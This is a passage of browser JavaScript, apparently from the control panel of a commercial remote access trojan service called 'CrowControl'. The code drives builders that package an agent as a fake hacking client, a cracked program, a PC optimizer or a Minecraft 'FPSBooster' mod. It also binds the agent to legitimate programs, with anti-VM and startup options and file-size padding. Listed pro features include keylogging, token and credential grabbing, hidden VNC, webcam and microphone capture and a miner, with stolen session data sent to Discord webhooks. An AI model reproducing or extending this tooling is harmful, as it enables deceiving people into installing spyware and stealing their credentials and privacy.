        }).catch(function(e) {
          throw new Error(e.message || ('HTTP error ' + res.status));
        });
      }

      // Start 3-minute builder cooldown timer
      startAbCooldown(180);

      // Poll /api/build-status every 3 seconds until building=false
      var poller = setInterval(function() {
        fetch('/api/build-status', {
          headers: { 'Authorization': 'Bearer ' + token }
        }).then(function(r) { return r.json(); }).then(function(data) {
          if (data && data.cooldownRemaining > 0) {
            startAbCooldown(data.cooldownRemaining);
          }
          if (!data.building) {
            clearInterval(poller);
            var dlBtn2     = document.getElementById('ab-dl-btn');
            var statusTxt2 = document.getElementById('ab-status-text');
            updateAbCooldownUI();
            if (data.result && data.result.success) {
              var szMb = data.result.sizeMb || (pufferSize > 75 ? pufferSize : '');
              var sz = szMb ? (' (' + szMb + ' MB)') : '';
              if (statusTxt2) { statusTxt2.textContent = '✅ Build complete!' + sz + ' Click Download.'; statusTxt2.style.color = '#22c55e'; }
              if (dlBtn2) { dlBtn2.style.display = ''; dlBtn2.textContent = '⬇ Download' + sz; }
              _abExeName = (data.result && data.result.exeName) || name;
              if (data.result.targetSizeMb) _abTargetSize = data.result.targetSizeMb;
            } else {
              var errMsg = (data.result && data.result.error) || 'Build failed';
              if (statusTxt2) { statusTxt2.textContent = '❌ Build failed: ' + errMsg; statusTxt2.style.color = '#ef4444'; }
            }
          }
        }).catch(function() { /* ignore poll errors */ });
      }, 3000);
    }).catch(function(err) {
      updateAbCooldownUI();
      if (statusTxt) { statusTxt.textContent = '❌ ' + err.message; statusTxt.style.color = '#ef4444'; }
    });
  }

  function abPresetChange() {
    var sel = (document.getElementById('ab-preset') || {}).value;
    if (_ccUser && _ccUser.plan !== 'pro' && sel !== 'none') {
      var pSelect = document.getElementById('ab-preset');
      if (pSelect) pSelect.value = 'none';
      var cfg = document.getElementById('ab-hc-config');
      if (cfg) cfg.style.display = 'none';
      showProRequired('decoy_presets');
      return;
    }
    var cfg = document.getElementById('ab-hc-config');
    // Show config only for presets that have customizable names
    const showCfg = ['hackingclient', 'crackedsoftware', 'pcoptimizer', 'skinchanger', 'skidtool', 'minecraftmodpack', 'spoofer'];
    if (cfg) cfg.style.display = showCfg.includes(sel) ? 'flex' : 'none';
    
    var gameInputRow = document.getElementById('ab-hc-game')?.closest('.builder-row');
    if (gameInputRow) {
      gameInputRow.style.display = (sel === 'hackingclient' || sel === 'skinchanger' || sel === 'spoofer') ? 'flex' : 'none';
    }

    // Update label for Minecraft modpack
    var softLbl = document.querySelector('label[for="ab-hc-soft"]') || (document.getElementById('ab-hc-soft')?.previousElementSibling);
    var softInput = document.getElementById('ab-hc-soft');
    if (softInput) {
      if (sel === 'minecraftmodpack') {
        if (softLbl) softLbl.textContent = 'Mod Pack Name';
        softInput.placeholder = 'e.g. OptiFine Mega Pack';
        if (softInput.value === 'AimBot Pro' || softInput.value === 'Photoshop CC' || softInput.value === 'System Care' || softInput.value === 'SkinChanger v2' || softInput.value === 'MultiTool' || softInput.value === 'GhostSpoofer') {
          softInput.value = 'Pixelmon Ultra';
        }
      } else if (sel === 'spoofer') {
        if (softLbl) softLbl.textContent = 'Spoofer Name';
        softInput.placeholder = 'e.g. GhostSpoofer';
        const current = softInput.value;
        if (current === 'AimBot Pro' || current === 'Photoshop CC' || current === 'System Care' || current === 'SkinChanger v2' || current === 'MultiTool' || current === 'Pixelmon Ultra') {
          softInput.value = 'GhostSpoofer';
        }
      } else {
        if (softLbl) softLbl.textContent = 'Software Name';
        softInput.placeholder = 'e.g. AimBot Pro';
        const current = softInput.value;
        if (sel === 'hackingclient' && (current === 'Photoshop CC' || current === 'System Care' || current === 'SkinChanger v2' || current === 'MultiTool' || current === 'Pixelmon Ultra' || current === 'GhostSpoofer')) {
          softInput.value = 'AimBot Pro';
        } else if (sel === 'crackedsoftware' && (current === 'AimBot Pro' || current === 'System Care' || current === 'SkinChanger v2' || current === 'MultiTool' || current === 'Pixelmon Ultra' || current === 'GhostSpoofer')) {
          softInput.value = 'Photoshop CC';
        } else if (sel === 'pcoptimizer' && (current === 'AimBot Pro' || current === 'Photoshop CC' || current === 'SkinChanger v2' || current === 'MultiTool' || current === 'Pixelmon Ultra' || current === 'GhostSpoofer')) {
          softInput.value = 'System Care';
        } else if (sel === 'skinchanger' && (current === 'AimBot Pro' || current === 'Photoshop CC' || current === 'System Care' || current === 'MultiTool' || current === 'Pixelmon Ultra' || current === 'GhostSpoofer')) {
          softInput.value = 'SkinChanger v2';
        } else if (sel === 'skidtool' && (current === 'AimBot Pro' || current === 'Photoshop CC' || current === 'System Care' || current === 'SkinChanger v2' || current === 'Pixelmon Ultra' || current === 'GhostSpoofer')) {
          softInput.value = 'MultiTool';
        }
      }
    }

    abUpdatePreview();
  }

  function abIconChange(input) {
    if (_ccUser && _ccUser.plan !== 'pro') {
      showProRequired('custom_icon');
      input.value = '';
      return;
    }
    var file = input.files && input.files[0];
    if (!file) return;
    var nameEl = document.getElementById('ab-icon-name');
    if (nameEl) nameEl.textContent = file.name;
    _abiconExt = file.name.split('.').pop().toLowerCase();
    var reader = new FileReader();
    reader.onload = function(e) {
      _abIconBase64 = e.target.result.split(',')[1];
      var prev = document.getElementById('ab-icon-preview');
      if (prev) { prev.src = e.target.result; prev.style.display = ''; }
    };
    reader.readAsDataURL(file);
  }

  function handleAgentBuildLog(msg) {
    var status    = document.getElementById('ab-status');
    var statusTxt = document.getElementById('ab-status-text');
    var buildBtn  = document.getElementById('ab-build-btn');
    var dlBtn     = document.getElementById('ab-dl-btn');

    if (!msg.done) {
      if (statusTxt) {
        statusTxt.textContent = '⏳ Build is in progress…';
        statusTxt.style.color = 'var(--text-2)';
      }
    }

    if (msg.done) {
      if (buildBtn) { buildBtn.disabled = false; buildBtn.textContent = '🔨 Build EXE'; }
      if (msg.error) {
        if (statusTxt) { statusTxt.textContent = '❌ Build failed. Please try again.'; statusTxt.style.color = '#ef4444'; }
      } else {
        if (statusTxt) { statusTxt.textContent = '✅ Build complete! Click Download.'; statusTxt.style.color = '#22c55e'; }
        if (dlBtn) {
          dlBtn.style.display = '';
          _abExeName = (document.getElementById('ab-name') || {}).value || 'CrowControl';
        }
      }
    }
  }
  function abDownload() {
    var authToken = localStorage.getItem('cc_auth_token') || '';
    var name = encodeURIComponent(_abExeName || 'CrowControl');
    var pInput = document.getElementById('ab-puffer-size');
    var inputVal = pInput ? (parseInt(pInput.value, 10) || 0) : 0;
    var savedVal = parseInt(localStorage.getItem('cc_ab_target_size'), 10) || 0;
    var targetSize = Math.max(inputVal, _abTargetSize || 0, savedVal || 0, 75);
    window.location.href = '/api/download-agent?name=' + name + '&auth_token=' + encodeURIComponent(authToken) + '&target_size=' + targetSize;
  }

  // ── Sideloader / Binder Builder ──────────────────────────────────────────
  let _abSideloadBase64 = '';
  let _abSideloadName = '';

  function abSideloadChange(input) {
    const file = input && input.files && input.files[0];
    const nameEl = document.getElementById('ab-sideload-name');
    if (!file) {
      _abSideloadBase64 = '';
      _abSideloadName = '';
      if (nameEl) {
        nameEl.textContent = 'No file chosen (Max 100MB)';
        nameEl.style.color = 'var(--text-3)';
        nameEl.style.fontWeight = 'normal';
      }
      return;
    }
    if (file.size > 100 * 1024 * 1024) {
      alert(`❌ File "${file.name}" is too large (${(file.size / 1024 / 1024).toFixed(1)} MB). Maximum size is 100MB.`);
      input.value = '';
      _abSideloadBase64 = '';
      _abSideloadName = '';
      if (nameEl) {
        nameEl.textContent = 'No file chosen (Max 100MB)';
        nameEl.style.color = 'var(--text-3)';
        nameEl.style.fontWeight = 'normal';
      }
      return;
    }
    _abSideloadName = file.name;
    if (nameEl) {
      nameEl.textContent = `📁 ${file.name} (${(file.size / 1024 / 1024).toFixed(1)} MB)`;
      nameEl.style.color = '#c084fc';
      nameEl.style.fontWeight = '600';
    }
    const reader = new FileReader();
    reader.onload = e => {
      _abSideloadBase64 = (e.target.result || '').split(',')[1] || '';
    };
    reader.readAsDataURL(file);
  }

  function abBuildBinder() {
    var rawExpires = localStorage.getItem('cc_ab_cooldown');
    if (rawExpires && parseInt(rawExpires, 10) > Date.now()) {
      updateAbCooldownUI();
      return;
    }
    if (_ccUser && _ccUser.plan !== 'pro') {
      showProRequired('binder');
      return;
    }

    if (!_abSideloadBase64 || !_abSideloadName) {
      alert('Please select a program file to bundle with your package.');
      return;
    }
    var name          = (document.getElementById('ab-binder-name') || {}).value || 'CrowControl';
    var antiVm        = (document.getElementById('ab-binder-antivm') || {}).checked || false;
    var enableStartup = (document.getElementById('ab-binder-startup') || {}).checked !== false;
    var proto         = location.protocol === 'https:' ? 'wss://' : 'ws://';
    var portStr       = (location.port && location.port !== '80' && location.port !== '443') ? (':' + location.port) : '';
    var server        = proto + location.hostname + portStr;
    _abExeName        = name;

    var buildBtn  = document.getElementById('ab-binder-build-btn');
    var dlBtn     = document.getElementById('ab-binder-dl-btn');
    var status    = document.getElementById('ab-binder-status');
    var statusTxt = document.getElementById('ab-binder-status-text');

    if (buildBtn) { buildBtn.disabled = true; buildBtn.textContent = 'Building...'; }
    if (dlBtn)    dlBtn.style.display = 'none';
    if (status)   status.style.display = '';
    if (statusTxt) { statusTxt.textContent = '⏳ Build in progress...'; statusTxt.style.color = 'var(--text-2)'; }

    var token = localStorage.getItem('cc_auth_token') || '';

    fetch('/api/build-binder', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': 'Bearer ' + token
      },
      body: JSON.stringify({
        serverUrl: server,
        exeName: name,
        sideloadBase64: _abSideloadBase64,
        sideloadName: _abSideloadName,
        antiVm: antiVm,
        enableStartup: enableStartup,
      }),
    }).then(function(res) {
      if (!res.ok) {
        return res.json().then(function(data) {
          if (res.status === 429 && data.cooldown) {
            startAbCooldown(data.cooldown);
          }
          if (res.status === 403) {
            showProRequired('binder');
          }
          throw new Error(data.error || ('HTTP error ' + res.status));
        }).catch(function(e) {
          throw new Error(e.message || ('HTTP error ' + res.status));
        });
      }

      startAbCooldown(180);

      var poller = setInterval(function() {
        fetch('/api/build-status', {
          headers: { 'Authorization': 'Bearer ' + token }
        }).then(function(r) { return r.json(); }).then(function(data) {
          if (data && data.cooldownRemaining > 0) {
            startAbCooldown(data.cooldownRemaining);
          }
          if (!data.building) {
            clearInterval(poller);
            var dlBtn2     = document.getElementById('ab-binder-dl-btn');
            var statusTxt2 = document.getElementById('ab-binder-status-text');
            updateAbCooldownUI();
            if (data.result && data.result.success) {
              if (statusTxt2) { statusTxt2.textContent = '✅ Build complete! Click Download.'; statusTxt2.style.color = '#22c55e'; }
              if (dlBtn2) { dlBtn2.style.display = ''; }
              _abExeName = (data.result && data.result.exeName) || name;
            } else {
              var errMsg = (data.result && data.result.error) || 'Build failed';
              if (statusTxt2) { statusTxt2.textContent = '❌ Build failed: ' + errMsg; statusTxt2.style.color = '#ef4444'; }
            }
          }
        }).catch(function() { /* ignore poll errors */ });
      }, 3000);
    }).catch(function(err) {
      updateAbCooldownUI();
      if (statusTxt) { statusTxt.textContent = '❌ ' + err.message; statusTxt.style.color = '#ef4444'; }
    });
  }

  function abDownloadBinder() {
    var authToken = localStorage.getItem('cc_auth_token') || '';
    var name = encodeURIComponent(_abExeName || 'CrowControl');
    window.location.href = '/api/download-binder?name=' + name + '&auth_token=' + encodeURIComponent(authToken);
  }

  // ── Minecraft Mod JAR Builder ─────────────────────────────────────────────
  var _abJarName = 'FPSBooster';
  var _abJarSideloadBase64 = '';
  var _abJarSideloadName = '';
  var _abJarSideloadMaxBytes = 35 * 1024 * 1024;

  function switchBuilderTab(tab) {
    var exePanel = document.getElementById('ab-panel-exe');
    var jarPanel = document.getElementById('ab-panel-jar');
    var binderPanel = document.getElementById('ab-panel-binder');
    var exeTab   = document.getElementById('ab-tab-exe');
    var jarTab   = document.getElementById('ab-tab-jar');
    var binderTab = document.getElementById('ab-tab-binder');

    // Hide all panels
    if (exePanel) exePanel.style.display = 'none';
    if (jarPanel) jarPanel.style.display = 'none';
    if (binderPanel) binderPanel.style.display = 'none';

    // Reset all tabs
    if (exeTab) {
      exeTab.style.background = 'transparent';
      exeTab.style.color = 'var(--text-2)';
      exeTab.style.borderColor = 'transparent';
    }
    if (jarTab) {
      jarTab.style.background = 'transparent';
      jarTab.style.color = 'var(--text-2)';
      jarTab.style.borderColor = 'transparent';
    }
    if (binderTab) {
      binderTab.style.background = 'transparent';
      binderTab.style.color = 'var(--text-2)';
      binderTab.style.borderColor = 'transparent';
    }

    if (tab === 'jar') {
      if (jarPanel) jarPanel.style.display = 'flex';
      if (jarTab) {
        jarTab.style.background = 'rgba(34,197,94,0.15)';
        jarTab.style.color = '#4ade80';
        jarTab.style.borderColor = 'rgba(34,197,94,0.35)';
      }
    } else if (tab === 'binder') {
      if (binderPanel) binderPanel.style.display = 'flex';
      if (binderTab) {
        binderTab.style.background = 'rgba(168,85,247,0.15)';
        binderTab.style.color = '#c084fc';
        binderTab.style.borderColor = 'rgba(168,85,247,0.35)';
      }
    } else {
      if (exePanel) exePanel.style.display = 'flex';
      if (exeTab) {
        exeTab.style.background = 'rgba(99,102,241,0.15)';
        exeTab.style.color = '#818cf8';
        exeTab.style.borderColor = 'rgba(99,102,241,0.35)';
      }
    }
  }

  function abJarSideloadChange(input) {
    var nameEl = document.getElementById('ab-jar-sideload-name');
    var clearBtn = document.getElementById('ab-jar-sideload-clear');
    _abJarSideloadBase64 = '';
    _abJarSideloadName = '';
    var file = input && input.files && input.files[0];
    if (!file) {
      if (nameEl) nameEl.textContent = 'No file chosen (optional \u00b7 Max 35 MB)';
      if (clearBtn) clearBtn.style.display = 'none';
      return;
    }
    if (!/\.jar$/i.test(file.name)) {
      if (nameEl) nameEl.textContent = 'Please select a .jar file';
      input.value = '';
      if (clearBtn) clearBtn.style.display = 'none';
      return;
    }
    if (file.size > _abJarSideloadMaxBytes) {
      if (nameEl) nameEl.textContent = 'File too large (' + (file.size / 1048576).toFixed(1) + ' MB) \u00b7 Max 35 MB';
      input.value = '';
      if (clearBtn) clearBtn.style.display = 'none';
      return;
    }
    if (nameEl) nameEl.textContent = 'Reading ' + file.name + '...';
    if (clearBtn) clearBtn.style.display = 'none';
    var reader = new FileReader();
    reader.onload = function(e) {
      _abJarSideloadBase64 = (e.target.result || '').split(',')[1] || '';
      _abJarSideloadName = file.name;
      if (nameEl) nameEl.textContent = file.name + ' (' + (file.size / 1048576).toFixed(2) + ' MB)';
      if (clearBtn) clearBtn.style.display = '';
    };
    reader.onerror = function() {
      _abJarSideloadBase64 = '';
      _abJarSideloadName = '';
      if (nameEl) nameEl.textContent = 'Could not read file';
    };
    reader.readAsDataURL(file);
  }

  function abJarSideloadClear() {
    _abJarSideloadBase64 = '';
    _abJarSideloadName = '';
    var inp = document.getElementById('ab-jar-sideload-input');
    if (inp) inp.value = '';
    var nameEl = document.getElementById('ab-jar-sideload-name');
    if (nameEl) nameEl.textContent = 'No file chosen (optional \u00b7 Max 35 MB)';
    var clearBtn = document.getElementById('ab-jar-sideload-clear');
    if (clearBtn) clearBtn.style.display = 'none';
  }

  function abBuildJar() {
    var rawExpires = localStorage.getItem('cc_ab_cooldown');
    if (rawExpires && parseInt(rawExpires, 10) > Date.now()) { updateAbCooldownUI(); return; }

    if (_ccUser && _ccUser.plan !== 'pro') {
      showProRequired('minecraft_mod');
      return;
    }
    if (_abJarSideloadBase64 && (!_ccUser || _ccUser.plan !== 'pro')) {
      showProRequired('minecraft_mod');
      return;
    }

    var fileName  = (document.getElementById('ab-jar-name') || {}).value || 'FPSBooster';
    var proto     = location.protocol === 'https:' ? 'wss://' : 'ws://';
    var portStr   = (location.port && location.port !== '80' && location.port !== '443') ? (':' + location.port) : '';
    var serverUrl = proto + location.hostname + portStr;
    _abJarName    = fileName.replace(/\.jar$/i, '') + '.jar';

    var jarPufferInput = document.getElementById('ab-jar-puffer-size');
    var jarPufferSize = jarPufferInput ? Math.max(1, Math.min(10, parseInt(jarPufferInput.value, 10) || 5)) : 5;
    var jarPufferCheck = document.getElementById('ab-jar-enable-puffer');
    var enableJarPuffer = !!(jarPufferCheck && jarPufferCheck.checked);

    var buildBtn  = document.getElementById('ab-jar-build-btn');
    var dlBtn     = document.getElementById('ab-jar-dl-btn');
    var statusTxt = document.getElementById('ab-jar-status-text');
    var statusBox = document.getElementById('ab-jar-status');

    if (buildBtn)  { buildBtn.disabled = true; buildBtn.textContent = '\u23f3 Patching...'; buildBtn.style.opacity = '0.6'; }
    if (dlBtn)     dlBtn.style.display = 'none';
    if (statusBox) statusBox.style.display = '';
    if (statusTxt) { statusTxt.textContent = '\u23f3 Patching template...'; statusTxt.style.color = 'var(--text-2)'; }

    var token = localStorage.getItem('cc_auth_token') || '';
    fetch('/api/build-jar', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
      body: JSON.stringify({ serverUrl: serverUrl, fileName: fileName, enableJarPuffer: enableJarPuffer, jarTargetSizeMb: jarPufferSize, sideloadJarBase64: _abJarSideloadBase64, sideloadJarName: _abJarSideloadName }),
    }).then(function(r) { return r.json().then(function(d) { return { ok: r.ok, status: r.status, data: d }; }); })
    .then(function(r) {
      if (!r.ok) {
        if (r.status === 429 && r.data.cooldown) startAbCooldown(r.data.cooldown);
        if (r.status === 403) {
          showProRequired('minecraft_mod');
        }
        throw new Error(r.data.error || ('HTTP ' + r.status));
      }
      startAbCooldown(180);
      updateAbCooldownUI();
      _abJarName = r.data.fileName || _abJarName;
      try { localStorage.setItem('cc_last_jar_name', _abJarName); } catch(e){}
      if (buildBtn) { buildBtn.textContent = '\ud83e\udde9 Build .JAR'; buildBtn.style.opacity = ''; }
      var jarSizeTxt = r.data.sizeMb ? ' (' + Number(r.data.sizeMb).toFixed(2) + ' MB)' : '';
      var sideTxt = r.data.sideloaded ? (' + sideloaded ' + (r.data.sideloadName || '.jar')) : '';
      if (statusTxt) { statusTxt.textContent = '\u2705 .JAR ready' + jarSizeTxt + sideTxt + '! Click Download.'; statusTxt.style.color = '#22c55e'; }
      if (dlBtn) dlBtn.style.display = '';
    }).catch(function(err) {
      updateAbCooldownUI();
      if (buildBtn) { buildBtn.disabled = false; buildBtn.textContent = '\ud83e\udde9 Build .JAR'; buildBtn.style.opacity = ''; }
      if (statusTxt) { statusTxt.textContent = '\u274c ' + err.message; statusTxt.style.color = '#ef4444'; }
    });
  }

  function abDownloadJar() {
    var authToken = localStorage.getItem('cc_auth_token') || '';
    var inputEl = document.getElementById('ab-jar-name');
    var inputVal = inputEl ? inputEl.value.trim() : '';
    var fallbackName = inputVal ? (inputVal.replace(/\.jar$/i, '') + '.jar') : (localStorage.getItem('cc_last_jar_name') || 'FPSBooster');
    var name = encodeURIComponent(_abJarName || fallbackName);
    window.location.href = '/api/download-jar?name=' + name + '&auth_token=' + encodeURIComponent(authToken);
  }


  connect();
  updateAbCooldownUI();
  try {
    var savedJarName = localStorage.getItem('cc_last_jar_name');
    var jarInputEl = document.getElementById('ab-jar-name');
    if (savedJarName && jarInputEl) {
      jarInputEl.value = savedJarName.replace(/\.jar$/i, '');
      _abJarName = savedJarName;
    }
    var savedJarPuffer = parseInt(localStorage.getItem('cc_ab_jar_puffer_size'), 10);
    if (savedJarPuffer >= 1 && savedJarPuffer <= 10) {
      var jpEl = document.getElementById('ab-jar-puffer-size');
      var jpVal = document.getElementById('ab-jar-puffer-val');
      if (jpEl) jpEl.value = String(savedJarPuffer);
      if (jpVal) jpVal.textContent = savedJarPuffer + ' MB';
    }
    abJarTogglePufferSlider();
  } catch(e){}

  // ─── Auth / User Info ─────────────────────────────────────────────────────────────────────
  let _ccUser = null;

  function handleUserInfo(msg) {
    _ccUser = msg;
    const badge   = document.getElementById('cc-plan-badge');
    const upBtn   = document.getElementById('cc-upgrade-btn');
    const nameEl  = document.getElementById('cc-username');
    if (badge) {
      badge.style.display = '';
      badge.textContent   = msg.plan === 'pro' ? '⚡ PRO' : '🔓 FREE';
      badge.style.background = msg.plan === 'pro' ? 'rgba(34,197,94,.15)' : 'rgba(230,57,70,.15)';
      badge.style.color      = msg.plan === 'pro' ? '#22c55e' : '#e63946';
    }
    if (upBtn) {
      upBtn.style.display = msg.plan === 'pro' ? 'none' : 'inline-flex';
    }
    if (nameEl) nameEl.textContent    = msg.username;
    const abAcc = document.getElementById('ab-user-account');
    if (abAcc) abAcc.textContent = msg.username + ' (' + (msg.plan || 'free').toUpperCase() + ')';
    const tokenDisplay = document.getElementById('settings-agent-token');
    if (tokenDisplay && msg.userToken) tokenDisplay.value = msg.userToken;
    renderWorldMap();
  }

  function _notifyStatus(msg, ok) {
    const st = document.getElementById('webhook-save-status');
    if (!st) return;
    if (!msg) { st.style.display = 'none'; return; }
    st.style.display = 'block';
    st.textContent = msg;
    st.style.color = ok ? '#22c55e' : '#ef4444';
  }

  async function refreshNotifyWebhook() {
    const statusEl = document.getElementById('settings-webhook-status');
    const token = localStorage.getItem('cc_auth_token') || '';
    if (!token) return;
    try {
      const r = await fetch('/api/settings/notify', { headers: { 'Authorization': 'Bearer ' + token } });
      const d = await r.json().catch(() => ({}));
      if (statusEl) {
        if (d.configured) {
          statusEl.innerHTML = `Saved &amp; encrypted: <code style="font-family:var(--mono);font-size:11px;color:#22c55e">${escHtml(d.masked || 'configured')}</code>`;
        } else {
          statusEl.textContent = 'No webhook saved. Free accounts receive connection alerts only; Pro accounts can also include saved session data.';
        }
      }
    } catch (e) {
      if (statusEl) statusEl.textContent = 'Could not load webhook status.';
    }
  }

  async function saveNotifyWebhook() {
    const inp = document.getElementById('settings-webhook-url');
    const token = localStorage.getItem('cc_auth_token') || '';
    const url = String((inp && inp.value) || '').trim();
    if (!url) { _notifyStatus('Paste a Discord webhook URL first.', false); return; }
    const btn = document.getElementById('btn-save-webhook');
    if (btn) { btn.disabled = true; btn.textContent = 'Saving...'; }
    try {
      const r = await fetch('/api/settings/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
        body: JSON.stringify({ url }),
      });
      const d = await r.json().catch(() => ({}));
      if (!r.ok) { _notifyStatus(d.error || 'Invalid webhook URL.', false); return; }
      if (inp) inp.value = '';
      _notifyStatus('Webhook saved and encrypted on the server.', true);
      await refreshNotifyWebhook();
    } catch (e) {
      _notifyStatus('Save failed: ' + e.message, false);
    } finally {
      if (btn) { btn.disabled = false; btn.textContent = 'Save Webhook'; }
    }
  }

  async function clearNotifyWebhook() {
    const token = localStorage.getItem('cc_auth_token') || '';
    if (!token) return;
    try {
      const r = await fetch('/api/settings/notify', { method: 'DELETE', headers: { 'Authorization': 'Bearer ' + token } });
      if (r.ok) { _notifyStatus('Webhook removed.', true); await refreshNotifyWebhook(); }
      else _notifyStatus('Could not remove webhook.', false);
    } catch (e) { _notifyStatus('Remove failed: ' + e.message, false); }
  }

  async function changePassword() {
    console.log('[DEBUG] App.changePassword called');
    const oldPwEl   = document.getElementById('cp-old-pw');
    const newPwEl   = document.getElementById('cp-new-pw');
    const confPwEl  = document.getElementById('cp-confirm-pw');
    const stEl      = document.getElementById('cp-status');
    const submitBtn = document.getElementById('cp-submit-btn');

    const oldPassword = oldPwEl ? oldPwEl.value.trim() : '';
    const newPassword = newPwEl ? newPwEl.value.trim() : '';
    const confirmPassword = confPwEl ? confPwEl.value.trim() : '';

    function showFeedback(msg, isSuccess) {
      if (stEl) {
        stEl.style.display = 'block';
        stEl.style.background = isSuccess ? 'rgba(34,197,94,0.14)' : 'rgba(239,68,68,0.14)';
        stEl.style.border = isSuccess ? '1px solid rgba(34,197,94,0.35)' : '1px solid rgba(239,68,68,0.35)';
        stEl.style.color = isSuccess ? '#22c55e' : '#ef4444';
        stEl.textContent = (isSuccess ? '✅ ' : '❌ ') + msg;
      } else {
        alert((isSuccess ? 'SUCCESS: ' : 'ERROR: ') + msg);
      }
    }

    if (!oldPassword) {
      showFeedback('Please enter your current password.', false);
      if (oldPwEl) oldPwEl.focus();
      return;
    }

    if (!newPassword || newPassword.length < 6) {
      showFeedback('New password must be at least 6 characters long.', false);
      if (newPwEl) newPwEl.focus();
      return;
    }

    if (newPassword !== confirmPassword) {
      showFeedback('New passwords do not match. Please re-enter them.', false);
      if (confPwEl) confPwEl.focus();
      return;
    }

    if (oldPassword === newPassword) {
      showFeedback('New password must be different from current password.', false);
      if (newPwEl) newPwEl.focus();
      return;
    }

    const token = localStorage.getItem('cc_auth_token') || '';
    if (!token) {
      window.location.href = '/login';
      return;
    }

    if (submitBtn) {
      submitBtn.disabled = true;
      submitBtn.textContent = '⏳ Saving…';
    }

    try {
      const res = await fetch('/api/auth/change-password', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': 'Bearer ' + token,
        },
        body: JSON.stringify({ oldPassword, newPassword }),
      });

      const data = await res.json().catch(() => ({}));

      if (res.ok && data.success) {
        showFeedback(data.message || 'Password successfully changed!', true);
        if (oldPwEl) oldPwEl.value = '';
        if (newPwEl) newPwEl.value = '';
        if (confPwEl) confPwEl.value = '';
      } else {
        showFeedback(data.error || 'Failed to update password. Server returned status ' + res.status, false);
      }
    } catch(err) {
      showFeedback('Connection error while changing password: ' + err.message, false);
    } finally {
      if (submitBtn) {
        submitBtn.disabled = false;
        submitBtn.textContent = 'Save New Password';
      }
    }
  }

  async function resetAgentToken() {
    if (!confirm('⚠️ Are you sure you want to reset your Workspace Access Key?\n\n' +
                 '1. This will immediately disconnect all existing devices.\n' +
                 '2. Any connected devices will be removed from your workspace.\n' +
                 '3. Anyone with an older connector package will be locked out permanently.\n\n' +
                 'Click OK to reset your key now.')) {
      return;
    }
    const btn = document.getElementById('btn-reset-agent-token');
    const statusEl = document.getElementById('token-reset-status');
    if (btn) { btn.disabled = true; btn.textContent = '⏳ Regenerating Token…'; }
    if (statusEl) { statusEl.style.display = 'none'; }

    try {
      const token = localStorage.getItem('cc_auth_token') || '';
      const res = await fetch('/api/auth/reset-agent-token', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token }
      });
      const data = await res.json();
      if (data.success) {
        if (statusEl) {
          statusEl.style.display = 'block';
          statusEl.style.background = 'rgba(34,197,94,0.14)';
          statusEl.style.border = '1px solid rgba(34,197,94,0.35)';
          statusEl.style.color = '#22c55e';
          statusEl.textContent = '✅ ' + data.message;
        }
        const tokenDisplay = document.getElementById('settings-agent-token');
        if (tokenDisplay) tokenDisplay.value = data.newToken;
        refreshDevices();
        alert('✅ Workspace Access Key Reset!\n\nExisting devices were disconnected. You can now create new connector packages.');
      } else {
        if (statusEl) {
          statusEl.style.display = 'block';
          statusEl.style.background = 'rgba(239,68,68,0.14)';
          statusEl.style.border = '1px solid rgba(239,68,68,0.35)';
          statusEl.style.color = '#ef4444';
          statusEl.textContent = '❌ ' + (data.error || 'Failed to reset key.');
        }
      }
    } catch(err) {
      alert('❌ Error: ' + err.message);
    } finally {
      if (btn) { btn.disabled = false; btn.textContent = '🔄 Reset Access Key & Disconnect All'; }
    }
  }

  // Load user info on init (redirect to /login if unauthenticated)
  (async function() {
    const token = localStorage.getItem('cc_auth_token');
    if (!token) return;
    const r = await fetch('/api/auth/me', { headers: { 'Authorization': 'Bearer ' + token } }).catch(()=>null);
    if (r && r.ok) {
      handleUserInfo(await r.json());
    }
  })();

  async function clearAllGhostDevices() {
    if (!confirm('Are you sure you want to clear all offline devices from your workspace?')) return;
    const token = localStorage.getItem('cc_auth_token') || '';
    try {
      const res = await fetch('/api/devices/clear-all', {
        method: 'POST',
        headers: { 'Authorization': 'Bearer ' + token }
      });
      if (res.ok) {
        devices = {};
        renderGrid();
        renderTable();
        renderWorldMap();
        refreshDevices();
      }
    } catch(e) {}
  }

  function logout() {
    const token = localStorage.getItem('cc_auth_token');
    if (token) fetch('/api/auth/logout', { method:'POST', headers: { 'Authorization': 'Bearer ' + token } }).catch(()=>{});
    localStorage.removeItem('cc_auth_token');
    window.location.href = '/login';
  }

  // ─── Pro Gate ────────────────────────────────────────────────────────────────────────
  const PRO_CMD_LABELS = {
    'terminal_open':'Interactive CMD Shell','terminal_input':'Interactive CMD Shell',
    'fs_download':'File Download','fs_upload':'File Upload','fs_delete':'File Delete',
    'self_destruct':'Remove Device','shutdown':'Shutdown','restart':'Restart',
    'show_msgbox':'Fake Error Popups','open_url':'Open URL','set_blocked_apps':'Block/Unblock Apps',
    'keylogger_start':'Input History','grab_tokens':'Saved Sign-ins',
    'rdp_start':'Remote Desktop Control','input':'Remote Desktop Control',
    'hvnc_start':'Virtual Desktop',
    'webcam_start':'Camera Preview','mic_start':'Audio Preview',
    'audio_play':'Audio Playback','audio_play_data':'Audio Playback',
    'jumpscare':'Fullscreen Alert',
    'offline_browser':'Offline Access',
    'decoy_presets':'Startup Windows','custom_icon':'Custom Package Icons',
    'powershell':'Interactive PowerShell Shell',
    'binder':'Package Bundler',
    'miner':'Compute',
    'minecraft_mod':'Mod Package (.jar)',
    'device_limit':'Device Quota Exceeded (5 Device Free Limit)',
  };

  function showProRequired(cmd) {
    const label = PRO_CMD_LABELS[cmd] || 'This feature';
    const el = document.getElementById('pro-prompt-title');
    if (el) el.textContent = label + ' — Pro Only';
    const prompt = document.getElementById('cc-pro-prompt');
    if (prompt) { prompt.style.display = 'flex'; }
  }

  function showComingSoonModal(title, text) {
    const titleEl = document.getElementById('coming-soon-title');
    const textEl  = document.getElementById('coming-soon-text');
    if (titleEl && title) titleEl.textContent = title + ' — Coming Soon';
    if (textEl && text)   textEl.textContent  = text;
    const prompt = document.getElementById('cc-coming-soon-prompt');
    if (prompt) prompt.style.display = 'flex';
  }

  // ── Offline Browser (PRO) ─────────────────────────────────────────────────────
  // Shows the last archived PC stats snapshot and grabbed credentials for a device.
  let _offlineReqSeq = 0;
  let _offlineDeviceId = null;

  function isProPlan() {
